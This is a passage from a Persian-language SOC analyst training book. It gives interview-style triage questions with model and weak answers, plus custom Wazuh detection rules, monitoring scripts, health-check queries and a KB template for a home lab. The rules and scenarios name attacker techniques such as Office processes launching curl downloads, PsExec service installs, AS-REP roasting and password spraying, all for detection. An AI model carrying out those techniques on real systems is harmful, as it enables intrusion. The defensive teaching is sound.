- ‏base64 را decode می‌کنم. می‌خواهم ببینم واقعاً چه کاری می‌کند.
- ‏task را پیدا می‌کنم : 4698، چه کسی و کی ساخت.
- آن را با یک change یا تأیید صاحب task تطبیق می‌دهم.
- بررسی می‌کنم command line در روزهای قبل همین بوده یا نه.
- اگر همه جور بود : BTP. ‏tuning روی کل command line دقیق، نه روی parent.

مصاحبه‌گر چه می‌سنجد : این‌که به حرف همکار اعتماد می‌کنی یا به evidence. و این‌که تفاوت «صاحب» و «محتوا» را می‌فهمی.

جواب ضعیف : «parent ‏Task Scheduler و کاربر SYSTEM است، پس سیستمی است. FP، ‏allowlist روی parent.»
چرا ضعیف : ‏T-1088 نشان داد task مهاجم هم parent ‏Schedule دارد. ‏allowlist روی parent کل persistence با task را کور می‌کند. و این FP هم نیست. فعالیت واقعاً رخ داده.

سؤال ادامه : «اگر IT نخواهد `-enc` را کنار بگذارد چه؟»
جواب کوتاه : استثنا روی hash کل command line دقیق، با انقضا. هر تغییر در متن، alert را برمی‌گرداند.

### ‏I2 : اسکنر داخلی، شکست و بعد موفقیت

جواب نمونه :

- اول سؤال : موفقیت برای همان حسابی است که شکست خورده؟
- در T-1085 نبود : شکست‌ها `Guest` بودند، موفقیت `svc-vulnscan`.
- پس rule چیزی ادعا می‌کند که رخ نداده : «حدس رمز و بعد موفقیت». این FP است.
- ‏scan خودش مجاز است و در پنجره‌ی change است.
- ‏rule را اصلاح می‌کنم : ‏`same_field` روی نام کاربر.
- حساب اسکنر را جدا می‌پایم : از IP دیگر یا بیرون از پنجره، level بالا.

مصاحبه‌گر چه می‌سنجد : این‌که تعریف FP و BTP را دقیق می‌دانی. و این‌که فرض پنهان یک rule را پیدا می‌کنی.

جواب ضعیف : «BTP، چون اسکنر مجاز است. suppress برای 10.10.10.30.»
چرا ضعیف : ‏suppress کل IP، همان چیزی را کور می‌کند که مهاجم روی یک host آلوده‌ی مدیریت استفاده می‌کند. و verdict هم غلط است : شکست‌ها و موفقیت دو رویداد بی‌ربط‌اند.

سؤال ادامه : «اگر حساب اسکنر یک روز از WS02 ‏logon کرد؟»
جواب کوتاه : ‏TP تا خلافش ثابت شود. ‏credential ‏Local Admin همه‌ی workstation‌ها در دست کسی است. ‏escalate فوری.

### ‏I3 : ‏honeytoken ساعت یازده شب

جواب نمونه، سه کار اول :

- یک : همه‌ی alert‌های DC01 در چند ساعت گذشته را کنار هم می‌گذارم. honeytoken معمولاً قطعه‌ای از یک ماجرای بزرگ‌تر است.
- دو : ‏IP منبع را در همه‌ی منبع‌ها می‌گردم : 4625، 4768، 4624، و Zeek. دنبال موفقیت از همان IP هستم.
- سه : ‏escalate تلفنی با خلاصه‌ی همین دو، حتی قبل از تکمیل. honeytoken یعنی کسی فهرست AD را دارد.
- بعد : زنجیره را می‌سازم. در T-1089 : ‏AS-REP roast، ‏logon با حساب سرویس، LDAP، spray، یک موفقیت.

مصاحبه‌گر چه می‌سنجد : اولویت‌بندی، و این‌که فقط به همان یک alert خیره نمی‌مانی.

جواب ضعیف : «حساب svc-backup-old را قفل می‌کنم و می‌بینم چه کسی رمزش را دارد.»
چرا ضعیف : این حساب هیچ کاربردی ندارد و رمزش را هیچ‌کس ندارد. قفل کردنش هیچ چیزی را متوقف نمی‌کند و L1 هم اختیارش را ندارد. سؤال واقعی این است که فهرست با کدام حساب آمد.

سؤال ادامه : «spray تمام شد و یک حساب موفق شد. تا صبح چه می‌کنی؟»
جواب کوتاه : هر 15 دقیقه همه‌ی logon‌های آن حساب و آن IP را می‌گردم، چون rule همبستگی فقط یک ساعت می‌پاید. در T-1094 همان حساب 26 دقیقه بعد برگشت.

### ‏I4 : ‏alert ‏IDS ‏28 دقیقه قبل از علتش

جواب نمونه :

- ‏alert نمی‌تواند قبل از علتش باشد. پس یکی از ساعت‌ها غلط است.
- با یک کلید یکتا، مثل source port، مطمئن می‌شوم که این همان flow است.
- دو ساعت مستقل دیگر را مقایسه می‌کنم : ساعت host و ساعت manager در Wazuh.
- روی sensor ‏`chronyc tracking` و `date` را کنار یک host سالم می‌گیرم.
- دنبال علت : rollback، ‏snapshot با RAM، یا NTP قطع.
- رفع با `chronyc makestep`، و ثبت offset برای همه‌ی ticket‌های آن بازه.

مصاحبه‌گر چه می‌سنجد : این‌که به timestamp به‌عنوان داده نگاه می‌کنی که خودش ممکن است غلط باشد.

جواب ضعیف : «sensor بسته از دست می‌دهد، Suricata را restart می‌کنم.»
چرا ضعیف : alert وجود دارد، پس چیزی از دست نرفته. restart هیچ چیز را حل نمی‌کند و چند ثانیه ترافیک را از دست می‌دهی.

سؤال ادامه : «داده‌ی آن بازه را در SIEM اصلاح می‌کنی؟»
جواب کوتاه : نه. داده‌ی خام را دست نمی‌زنم. offset را در ticket و timeline ثبت می‌کنم.

### ‏I5 : ‏Office-spawns-cmd و یک KB

جواب نمونه :

- ‏KB فرض اولیه است، نه حکم.
- ‏event خام را کامل می‌خوانم، نه ستون بریده‌ی جدول.
- ‏command line را دقیقاً با KB مقایسه می‌کنم. در T-1094، بعد از یک ردیف فاصله، curl آمده بود.
- ‏hash فایل را با hash ‏KB مقایسه می‌کنم.
- ‏alert‌های دیگر همان host در همان دقیقه را نگاه می‌کنم : child process، PowerShell، شبکه.
- اگر یکی فرق داشت : KB معتبر نیست، ticket عادی triage می‌شود.

مصاحبه‌گر چه می‌سنجد : این‌که یک BTP شناخته‌شده را پوششی برای مهاجم می‌بینی، و این‌که مقایسه‌ی دقیق را به «شبیه است» ترجیح می‌دهی.

جواب ضعیف : «KB می‌گوید BTP، همان macro و همان parent است، می‌بندم.»
چرا ضعیف : مهاجمی که template مشترک را آلوده می‌کند، دقیقاً روی همین حساب باز می‌کند. شکل یکی است، محتوا نه.

سؤال ادامه : «KB را چطور می‌نویسی که دفعه‌ی بعد این اتفاق نیفتد؟»
جواب کوتاه : command line کامل دقیق، hash فایل، parent دقیق، مالک، انقضا، و این جمله که هر تفاوتی KB را باطل می‌کند.

## 7. افزوده‌ها

هر چیزی در این بخش «افزوده» است : پیشنهاد این فصل، که هنوز در lab اجرا و تست نشده.
اسکریپت‌ها `--selftest` دارند. اول آن را اجرا کن، بعد یک اجرای واقعی.
فایل‌ها در پوشه‌ی `L1-08/` هستند.

### 7.1 ‏rule‌های تازه (افزوده)

فایل : `L1-08-wazuh-rules.xml`. محدوده‌ی ID : 101800 تا 101899.

| ID | parent | level | از ticket | چه می‌کند |
|---|---|---|---|---|
| 101800 | 101705 | 3 | T-1080 | استثنای task ‏Inventory-Daily، فقط با command line دقیق |
| 101801 | 101210 | 3 | T-1085 | ‏svc-vulnscan از 10.10.10.30 در پنجره‌ی scan یکشنبه |
| 101802 | 60106، بعد از 60204 | 12 | T-1085 | موفقیت برای همان حسابی که چند بار شکست خورده |
| 101803 | 60106 | 12 | T-1085 | ‏svc-vulnscan از IP دیگر |
| 101806 | 60106 | 12 | T-1085 | ‏svc-vulnscan از 10.10.10.30 ولی در روزی جز یکشنبه |
| 101804 | 60106، 60122 | 10 | T-1086 | ‏svc-backup از جایی جز 10.10.10.30 |
| 101805 | 101207 | 12 | T-1090 | ‏login موفق MikroTik از IP ای بیرون از list مدیریت |
| 101810 | 530 | 10 | T-1093 | ‏partition ‏90 درصد یا بیشتر |
| 101811 | 531 | 12 | T-1093 | ‏partition ‏100 درصد |
| 101820 | 101700 | 14 | T-1094 | ‏Office-child با download، temp یا ردیف فاصله |
| 101825 | 60122، 60104 | 14 | T-1089 | ‏honeytoken در 4625 و 4771 |
| 101835 | 61138 | 8 | T-1091 | سرویس PSEXESVC |

نصب :

```bash
# روی wazuh (10.10.10.50)، root
cp L1-08-wazuh-rules.xml /var/ossec/etc/rules/
mkdir -p /var/ossec/etc/lists/l108
cp L1-08-mgmt-hosts.txt /var/ossec/etc/lists/l108/l108-mgmt-hosts
chown -R wazuh:wazuh /var/ossec/etc/rules/L1-08-wazuh-rules.xml /var/ossec/etc/lists/l108
# در ossec.conf، داخل <ruleset> یک خط اضافه کن :
#   <list>etc/lists/l108/l108-mgmt-hosts</list>
/var/ossec/bin/wazuh-analysisd -t && systemctl restart wazuh-manager
```

تأیید : ‏`wazuh-analysisd -t` بدون خطا. بعد با `/var/ossec/bin/wazuh-logtest` یک خط نمونه از هر ticket را بده و rule ‏ID را ببین. خط‌های نمونه در سربرگ فایل rule آمده‌اند.
‏parent‌های 60106، 60122، 60104، 60204، 61138، 530 و 531 از ruleset پیش‌فرض Wazuh 4.14 هستند. ‏parent‌های 1003xx، 1012xx و 1017xx از فصل‌های قبل.
‏rule ‏101805 به `L1-02-wazuh-rules.xml` وابسته است. اگر ID ‏login موفق MikroTik در آن فصل فرق دارد، `if_sid` را با آن تطبیق بده.

### 7.2 ‏list host‌های مدیریت (افزوده)

فایل : `L1-08-mgmt-hosts.txt`. منبع CDB برای 101805.
فقط host‌هایی که حق login به router دارند. امروز فقط SRV-LNX01 و wazuh (برای جمع‌آوری).
هر تغییر این فایل یک change است.

### 7.3 ‏threshold برای mirror داخلی (افزوده)

فایل : `L1-08-threshold.conf`، برای T-1082.
در SO 2.4 مثل L1-05 از راه SOC > Detections > TUNING وارد می‌شود. فایل نسخه‌ی کنترل‌شده با دلیل و انقضا است.
تأیید : روز بعد، 1050004 برای 10.10.10.30 صفر، ولی برای هر مقصد دیگر هنوز fire می‌کند. یک تست از Kali ‏(10.10.99.5) به‌عنوان مقصد همین را نشان می‌دهد.

### 7.4 ‏clock skew (افزوده)

فایل : `L1-08-clock-skew-check.py`. برای T-1092.
روی هر agent ‏Windows، زمان manager ‏(`timestamp`) را با زمان event در host ‏(`data.win.system.systemTime`) مقایسه می‌کند. میانه‌ی اختلاف را برای هر agent می‌دهد.
اجرا : روی wazuh یا SRV-LNX01، با همان متغیرهای محیطی L1-02 :

```bash
export WAZUH_INDEXER_URL=https://10.10.10.50:9200 WAZUH_INDEXER_USER=admin
export WAZUH_INDEXER_PASS='...'
python3 L1-08-clock-skew-check.py --insecure --minutes 60 --max-skew 5
python3 L1-08-clock-skew-check.py --selftest
```

خروجی : هر agent یک خط، OK یا SKEW. کد خروج 1 اگر یکی SKEW است.
محدودیت : تأخیر صف agent هم جزو اختلاف حساب می‌شود. پس اختلاف چند ثانیه‌ای طبیعی است. این اسکریپت ‏so01 را نمی‌بیند، چون agent ندارد. برای so01 ردیف 7.8.

### 7.5 ‏atypical travel بدون Entra ID P2 (افزوده)

فایل‌ها : `L1-08-geo-velocity.py` و `L1-08-geo-velocity-sample.csv`. جایگزین open source منطق T-1084.
ورودی : CSV با `time,user,ip,city,country,lat,lon,device_id`. هر منبعی که sign-in دارد : VPN، OWA، Keycloak، یا export ‏sign-in log.
منطق : برای هر کاربر، دو login پشت‌سرهم. فاصله با فرمول haversine، سرعت لازم. اگر بیش از 900 km/h بود، «impossible». اگر device یکی بود، یادداشت «same device : likely VPN or proxy».
اجرا :

```bash
python3 L1-08-geo-velocity.py L1-08-geo-velocity-sample.csv --max-kmh 900
python3 L1-08-geo-velocity.py --selftest
```

‏lat و lon باید در CSV باشد. اگر نیست، پایگاه GeoLite2 از MaxMind رایگان است ولی license key ثبت‌نامی می‌خواهد. این اسکریپت عمداً به آن وابسته نیست.
داده‌ی حساس : sign-in کاربر داده‌ی شخصی است. فقط روی SRV-LNX01، و خروجی در پوشه‌ی case.
محدودیت : ‏Entra یادگیری رفتار هر کاربر را دارد. این اسکریپت فقط فیزیک را می‌داند.

### 7.6 برگه‌ی امتیاز (افزوده)

فایل : `L1-08-scoresheet.csv`. یک ردیف برای هر ticket، ستون‌های بخش 2.2، و ستون verdict درست برای خودارزیابی بعد از حل.

### 7.7 ردیف‌های تازه برای silence check (افزوده)

این ردیف‌ها را در فهرست `SOURCES` در `L1-02-source-silence-check.py` اضافه کن. فایل L1-02 را این فصل تغییر نمی‌دهد. تغییر را خودت با یک change ثبت کن.

| name | query_string | حداکثر دقیقه | از ticket |
|---|---|---|---|
| ‏EX01 agent | `agent.name:"EX01"` | 15 | T-1091 |
| ‏EX01 Sysmon | `agent.name:"EX01" AND rule.groups:"sysmon"` | 60 | T-1091، بعد از لینک GPO |
| ‏WS01 Sysmon | `agent.name:"WS01" AND rule.groups:"sysmon"` | 60 | T-1093 |
| ‏SRV-LNX01 audit | `agent.name:"SRV-LNX01" AND rule.id:"100200"` | 30 | T-1093 |

‏SRV-LNX01 audit مهم‌ترین است : agent زنده ولی audit ساکت، همان T-1093.
و cron را از SRV-LNX01 به manager ‏(10.10.10.50) ببر. ناظر روی همان host ناظر نباشد.

### 7.8 ردیف‌های تازه برای health check هفتگی (افزوده)

| ردیف | چه | چطور | قبول |
|---|---|---|---|
| ‏17b | ساعت so01 | زمان 2100498 در SO منهای زمان Sysmon 3 همان curl در Wazuh، با source port یکسان | کمتر از 2 ثانیه |
| 18 | ساعت همه‌ی agent‌ها | `L1-08-clock-skew-check.py --minutes 60` | همه OK |
| 19 | ‏host ناشناس در LAN | ‏SO Hunt، 7 روز : `source.ip:10.10.10.0/24 AND NOT source.ip:(10.10.10.1 OR 10.10.10.2 OR 10.10.10.10 OR 10.10.10.15 OR 10.10.10.21 OR 10.10.10.22 OR 10.10.10.30 OR 10.10.10.50 OR 10.10.10.60) \| groupby source.ip` | صفر ردیف |
| 20 | فضای دیسک منبع‌ها | ‏`rule.id:(531 OR 101810 OR 101811)` در 7 روز | صفر |
| 21 | ‏telemetry سرورها | ‏Sysmon و 4688 برای هر host در OU=Servers در 24 ساعت | بیش از صفر |

ردیف 19 ‏T-1090 را در همان روز می‌گرفت. ردیف 1 (کارت‌های VM) هم باید هر هفته واقعاً اجرا شود.

### 7.9 قالب KB برای BTP شناخته‌شده (افزوده)

```text
KB-SOC-<n>   owner: <name>   created: <date> from <ticket>   expires: <date, max 90 days>
Rule(s)               : <rule.id>
Host scope            : <exact agent names>
User                  : <exact account>
Parent image          : <full path>
Parent command line   : <exact string>
Command line (exact)  : <exact string, copied from the JSON tab, not from a table column>
Command line SHA256   : <hash of the exact string>
File hash(es)         : <path> = <SHA256>, check with: <command>
Expected time window  : <days/hours>
Valid ONLY if every field above matches exactly. Any difference: this KB does not apply, triage normally.
```

## 8. منبع‌های چک‌شده

جست‌وجو در 12 دسامبر 2026، فقط برای مستندات دفاعی.

- ‏auditd.conf man page ‏(Debian، Ubuntu، Arch) و راهنمای hardening پروژه‌ی OpenStack ‏(V-38468) : مقدار پیش‌فرض `disk_full_action` برابر `SUSPEND`، و معنای آن (daemon زنده، بدون نوشتن).
- ‏Wazuh documentation 4.14، «Disk space utilization» : rule ‏531 فرزند 530 است و روی خروجی `df -P` در command monitoring کار می‌کند.
- ‏Microsoft Learn، «What are risk detections» (Entra ID Protection) و Microsoft Graph ‏riskDetection : ‏`unlikelyTravel` همان «Atypical travel» است، premium است، بدون license به‌صورت generic نشان داده می‌شود، و دوره‌ی یادگیری دارد.
- ‏Ubuntu Server documentation و blog درباره‌ی chrony : تنظیم پیش‌فرض `makestep 1 3`.
- ‏chrony documentation ‏(chrony.conf) : معنای `makestep` و `maxslewrate`.
- ‏Proxmox VE wiki، Network Configuration، و `datacenter.cfg` : پیش‌فرض پیشوند MAC کارت VM، ‏`BC:24:11`.
- ‏MITRE ATT&CK v20.1 ‏(attack.mitre.org) : T1686 و T1686.002 ‏(Disable or Modify System Firewall و Network Device Firewall)، T1685، تاکتیک TA0112 Defense Impairment، و صفحه‌ی منسوخ T1562.004 که به T1686 ارجاع می‌دهد.
- فصل‌های قبلی همین کتاب برای نام‌ها، ID‌ها و evidence : BASE-01 تا BASE-05، L1-01 تا L1-07، و `L1-03-as-built.md`.

## 9. جزئیات نامطمئن

این‌ها را در lab خودت چک کن. اگر فرق داشت، ticket یا rule را با آن تطبیق بده.

- متن دقیق پیام auditd هنگام suspend شدن، و این‌که `auditctl --signal resume` در نسخه‌ی auditd ‏Ubuntu ‏lab وجود دارد. روش جایگزین `service auditd restart` است.
- این‌که `lvextend` روی ریشه‌ی کاملاً پر، با نوشتن backup متادیتا در `/etc/lvm` مشکل پیدا می‌کند یا نه. در آن صورت `--autobackup n` و بعد `vgcfgbackup`.
- سرعت واقعی slew در chrony بعد از restore یک VM با RAM، و پیامی که chrony در این حالت در log می‌نویسد.
- فاصله‌ی تکرار rule ‏531 (ignore) و این‌که `df -P` در پیکربندی پیش‌فرض agent ‏Linux ‏Wazuh 4.14 فعال است یا فقط در ossec.conf manager.
- نام و مقدار دقیق فیلدهای sign-in در Entra : ‏`authenticationRequirement`، ‏`clientAppUsed` و متن «Mobile Apps and Desktop clients».
- مقدار `UserName` در `HKCU\Network\<letter>` وقتی drive با credential دیگری وصل شده است.
- این‌که اسکریپت‌های SMB در Nmap در scan با credential، هشت بار با `Guest` تلاش می‌کنند. تعداد دقیق به اسکریپت و نسخه بستگی دارد.
- ‏`OriginalFileName` ‏PsExec64 در Sysmon. ‏`psexec.c` در گزارش‌های عمومی دیده می‌شود، ولی در نسخه‌ی خودت چک کن.
- متن دقیق خط‌های log ‏RouterOS برای تغییر rule و افزودن کاربر (`filter rule changed by`، `user sysadm added by`).
- مسیر PCAP در Security Onion 2.4 ‏(`/nsm/pcap` در این فصل).
- اجرای `.hta` با `C:\Windows\SysWOW64\mshta.exe` به‌عنوان handler پیش‌فرض، و آرگومان‌های دقیق آن.
- محتوای `Zone.Identifier` برای فایل‌هایی که با blob و HTML smuggling دانلود می‌شوند، و انتقال MotW از ZIP به فایل استخراج‌شده در Explorer.
- شکل `::ffff:` در `IpAddress` رویداد 4768 در همه‌ی نسخه‌های Windows Server.
- رفتار `<time>` و `<weekday>` در Wazuh (ساعت محلی manager، و قالب `monday - saturday`)، و رفتار `not_address_match_key` با list ‏CDB.
- این‌که 4771 ‏(Kerberos pre-auth failed) در Wazuh 4.14 از مسیر 60104 می‌گذرد یا یک rule پیش‌فرض دیگر آن را زودتر می‌گیرد. با wazuh-logtest چک کن.
- این‌که در T-1080 متن base64 دقیقاً همان ScriptBlockText ‏4104 باشد. طول 484 و ته `dABpAG8AbgA=` از همین متن در UTF-16LE حساب شده.
- این‌که Sysmon 11 روی DC01 نوشتن فایل از راه SMB را با image ‏`System` ثبت می‌کند.
- قالب دقیق `/var/log/pve/tasks/index` در Proxmox. خط‌های این فصل خلاصه‌شده‌اند.
- این‌که نصب پیش‌فرض Ubuntu Server با LVM فقط نیمی از VG را به ریشه می‌دهد (در نسخه‌های اخیر، تا سقف مشخص).
- این‌که 4776 ناموفق honeytoken از مسیر 60104 به rule ‏100307 می‌رسد، و تداخل احتمالی rule‌های تازه‌ی 1018xx با rule‌های فصل‌های قبل (shadowing).
- این‌که Zeek در SO 2.4 فیلد `event.dataset:conn` را با همین نام برای query پیشنهادی می‌دهد.

